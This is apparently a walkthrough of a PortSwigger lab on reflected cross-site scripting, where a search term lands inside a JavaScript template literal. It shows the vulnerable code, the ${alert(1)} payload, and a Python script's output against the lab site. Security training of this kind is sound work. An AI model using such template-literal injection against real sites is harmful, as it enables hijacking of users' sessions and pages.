# Lab: Reflected XSS into a template literal with angle brackets, single, double quotes, backslash and backticks Unicode-escaped

### Instructions

This lab contains a reflected cross-site scripting vulnerability in the search blog functionality. The reflection occurs inside a template string with angle brackets, single, and double quotes HTML encoded, and backticks escaped. To solve this lab, perform a cross-site scripting attack that calls the `alert` function inside the template string. 

### Solution

Making a search and looking at the page source, we can see the app places search strings in a JS template literal:

```js
var message = `0 search results for 'testing'`;
document.getElementById('searchMessage').innerText = message;
```

We find we can trigger an alert by searching:

```js
${alert(1)}
```

Which throws an alert and marks the lab as solved.

### Python Solution

See `xss_21.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_21_reflected_xss_into_a_template_literal_with_angle_brackets_single_double_quotes_backslash_and_backticks_unicode-escaped]
└─$ python xss_21.py https://0a58000803adf6ef80d2ee09006300f7.web-security-academy.net/
[*] Performing XSS to trigger an alert
[+] Payload is: ${alert(1)}
[+] Lab solved!
```